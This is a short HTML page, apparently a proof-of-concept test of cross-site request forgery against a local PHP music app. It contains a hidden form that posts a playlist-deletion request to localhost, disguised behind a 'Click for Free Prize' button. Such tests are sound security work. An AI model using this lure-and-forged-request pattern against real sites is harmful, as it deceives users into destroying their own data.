<!DOCTYPE html>
<html>
<body>
    <h3>Simulated External Site. CSRF Playlist Deleting Test</h3>
    <form action="http://localhost:3000/php_functions/view_playlist.php" method="POST">
        <input type="hidden" name="delete" value="9">
        <button type="submit" name="delete_playlist">Click for Free Prize</button>
    </form>
</body>
</html>